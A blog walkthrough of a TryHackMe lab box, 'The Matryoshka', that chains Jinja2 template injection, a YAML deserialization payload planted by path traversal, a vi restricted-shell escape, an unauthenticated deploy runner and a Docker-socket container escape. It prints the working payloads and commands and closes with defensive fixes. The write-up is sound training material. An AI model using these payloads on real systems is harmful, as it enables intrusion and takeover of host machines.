---
title: "TryHackMe The Matryoshka: Six Rings to a Docker Escape"
date: 2026-12-26T20:05:00+05:30
lastmod: 2026-12-26T20:05:00+05:30
author: Animesh Roy
avatar: /img/avatar.jpeg
authorlink: https://anir0y.in
featureimage: img/thm-sq6/00-thumbnail.png

categories:
  - TryHackMe
tags:
  - tryhackme
  - thm
  - rooms
  - Side Quest
  - boot2root
  - ssti
  - docker escape
  - container escape
  - yaml deserialization
  - rbash escape
  - redis

draft: false
description: "The Matryoshka walkthrough: cut past 275 decoy ports to a Jinja2 SSTI portal, then a yaml.load builder, an unauth deploy runner, and a Docker-socket escape."
---

| <script src="https://tryhackme.com/badge/434937"></script>| <a class="twitter-follow-button" href="https://twitter.com/anir0y" data-size="large"> Follow @anir0y<a>|
|---|---|

SQ6: The Matryoshka is the sixth stop of the 2026 Side Quest, after [The Unwinnable Game](/post/thm-room-sq1-unwinnable-game/), [Box Office](/post/thm-room-sq2-box-office-4npjbgdt/), [Doctors Orders](/post/thm-room-sq3-doctors-orders/), [Hand-Me-Down](/post/thm-room-sq4-hand-me-down/), and [Silent Night](/post/thm-room-sq5-silent-night/). It is a Hard offensive boot2root worth 90 points, and it is one task with six flag questions: a box inside a box inside a box. The story is a staging server in Cypher Creek dressed up as town telemetry, deliberately flooded with noise so the real machine only opens once you separate the handful of live services from the decoys.

Every packet in this writeup leaves the AttackBox. The target is `10.49.188.107`.

## The noise is the defence

A full scan is the first trap. The box answers on a few hundred ports, and `nmap -sV` happily reports famous, juicy, completely fake services:

```
22/tcp    ftp     vsftpd 2.3.4
8080/tcp  http    Apache httpd 2.4.49   (CVE-2021-41773 bait)
9611/tcp  ftp     ProFTPD 1.3.3c        (CVE-2010-2075 bait)
```

None of that is real. The banners lie on purpose, and the flood ports sit in tidy bands (1500-1549, 2300-2349, 4100-4149, and so on). Trusting a banner here sends you down a CVE rabbit hole that goes nowhere.

The recon that actually works is body-hash dedup. Grab the root of every open port, hash the body, and keep only the ports whose body is unique. The decoys all serve one of a few identical pages; the real services each serve something different.

```bash
  # on the AttackBox, for every open port:
  curl -s -m4 "http://$T:$p/" | md5sum
  # keep the hashes that appear exactly once
```

That cuts ~275 ports down to a short list of real apps: an Operator Portal, an Incident Desk, an SSO page, an Elasticsearch-looking service, a pair of SSH daemons, and a scatter of small Flask search tools.

## Ring 1: the portal that renders your input

Three of the small Flask apps are search boxes that reflect your query, and `{{7*7}}` renders `49` in all of them. That looks like server-side template injection, but it is a sandbox: `{{7*'7'}}` reflects literally, `{{config}}` reflects literally, only bare arithmetic evaluates. It is a hand-rolled calculator, not Jinja2, and it has no path to code execution. Three decoys.

The real Operator Portal hides behind a spoofed `Apache/2.4.49` banner and a `/status?node=` form. The discriminator is the string-repeat test:

```
/status?node={{7*7}}    -> 49
/status?node={{7*'7'}}  -> 7777777     (real Jinja2)
```

`7777777` means a genuine template engine, so the standard Flask gadget gives RCE:

```
/status?node={{cycler.__init__.__globals__.os.popen('id;cat /app/flag.txt').read()}}
```

```
uid=0(root)  0f11fdee1bd9
THM{the_portal_was_only_the_first_wall}
```

Root, but root inside a container. The app source even says so, and points at a config: `/etc/relay/pipeline.conf` describes the ingest chain `drop -> collector -> builder`, with `collector` and `builder` living on the internal Docker bridge.

## Ring 2: feed the stream, see what it builds

The drop is an anonymous FTP box (`dropbox:21`) that takes telemetry lines shaped `timestamp|source|message`. The collector files each record under its `source` field as a filename, and the builder compiles manifests out of the manifest directory with an unsafe `yaml.load`. Those two facts chain into a path traversal plus a YAML deserialization.

The FTP drop is internal, so the upload runs from the portal container through the SSTI, using the only tools it has (python3, no curl or nc). The malicious line sets `source` to escape into the manifest directory and `message` to a one-line YAML payload:

```
2026-01-01T00:00:00Z|../manifests/pwn.yml|!!python/object/apply:subprocess.check_output [["python3","-c","CODE"]]
```

The builder loads it as root. Inner containers have no outbound tooling, so the cleanest output channel is the FTP dropbox itself: the payload reads the flag and uploads it back as a file you can then download.

```
builder: ac9f10e54506  uid=0(root)
THM{the_stream_compiles_what_you_feed_it}
```

The builder's environment is the real prize: `RELAY_DEPLOY_USER=relay` and `RELAY_DEPLOY_PASS` for the next hop.

{{< ad >}}

## Ring 3: a shell that isn't a shell

Those deploy credentials log in to the real SSH gate. The externally obvious SSH on 2222 is public-key only (a dead end); the live password gate is a second OpenSSH on another scrambled port, and it drops `relay` into `rbash` with a tiny `~/bin` of allowed commands. One of them is `vi`, which is `vim`, which is the escape:

```
:set shell=/bin/bash
:shell
```

Inside that shell the interpreter is bash (so `/dev/tcp` works), but `bash`, `sh`, `grep`, and friends are not on the restricted PATH, so you `source` scripts rather than run them. Sitting in `/usr/local/bin` is a SUID-root helper, `relay-token`, and it prints the flag no matter what you pass it:

```
-rwsr-xr-x 1 root root relay-token
THM{a_shell_that_isnt_a_shell}
```

## Ring 4: out of the box

The gate is dual-homed: it bridges the ingest network and a second Docker network. A `/dev/tcp` scan of that second network from the gate finds a deploy runner on `172.20.0.2:8000`, and it is unauthenticated:

```
Cypher Relay deploy runner
  POST /deploy   body = the deploy step (shell) to run in the sandbox
  example: curl -s http://orchestrator:8000/deploy -d 'ls -la /host'
```

The body is a raw shell command, run as root, in a sandbox that has the host filesystem bind-mounted at `/host`. The flag is one request away:

```
POST /deploy   cat /host/root/host_root.flag
THM{the_socket_was_the_skeleton_key}
```

(The Relay Admin login exposed externally is the same app behind auth: another decoy. The real runner only answers on the internal network, reached through the gate.)

## Ring 5: past the last wall

The obvious next move, `cat /host/opt/relay/vault/flag.txt`, fails with permission denied even though you are root in the sandbox. The deploy container is not fully privileged, so the vault stays shut. That is the last wall, and the way through it is the Docker socket mounted into the sandbox. Launch a brand-new container, fully privileged, with the host root mounted, and read the vault from there:

```
chroot /host docker -H unix:///run/docker.sock run --rm \
  --security-opt apparmor=unconfined -v /:/rootfs alpine:3.20 \
  sh -c 'cat /rootfs/opt/relay/vault/*'
```

`alpine:3.20` is already present on the host, so no pull is needed.

```
THM{root_in_a_box_is_not_root_on_the_mountain}
```

## Ring 6: the one service standing all alone

The last flag is reached on its own, not through the chain. Among the decoy flood is a swarm of fake Redis instances that reject every command, and one real one. You find it by pinging each candidate and keeping the server whose `INFO` reply is full-length instead of a stub:

```
real redis on :2341   (full INFO)
decoys               (tiny, "command not supported")
```

Read the keys directly:

```
GET cypher:note       -> nothing in this town is on the port you expect
GET cypher:side_flag  -> THM{nothing_in_this_town_is_where_it_should_be}
```

All six submit cleanly and the room ticks over to complete.

![TryHackMe The Matryoshka room complete, 90 points earned for six nested flags](/img/thm-sq6/room-complete.jpg)

## Why this works, and how to catch it

Each individual bug is textbook; the difficulty is entirely in finding the real services and then not stopping at the first container.

- The decoy flood works because defenders and attackers both trust banners and version strings. Fingerprint behaviour, not labels: a body-hash dedup or a protocol probe sees straight through a spoofed `Apache/2.4.49`.
- `render_template_string` on user input is the whole of ring one. Templates should never be built by string concatenation with request data. The arithmetic-only decoys are a nice reminder to confirm a real engine (`{{7*'7'}}`) before trusting `{{7*7}}`.
- `yaml.load` on attacker-controlled data is remote code execution; use `yaml.safe_load`. The path traversal that places the file comes from trusting a `source` field as a filename without normalising it.
- A restricted shell with `vi` in it is not restricted. Curate the allowed binaries with escapes in mind, and a SUID helper that returns secrets regardless of arguments is a logic flaw, not a shell.
- Mounting the Docker socket into any workload hands out host root. The deploy runner tried to sandbox itself with a limited bind mount, but the socket undoes all of it. If a service must talk to Docker, put a narrow broker in front of it, never the raw socket.

For the defender the loud signals are an internal web service running templated user input, a build worker that executes uploaded manifests, and any container that can see `/var/run/docker.sock`. Any one of those, on its own, is worth stopping the line for.

Room solved 100%: 1 task, 6 answers.
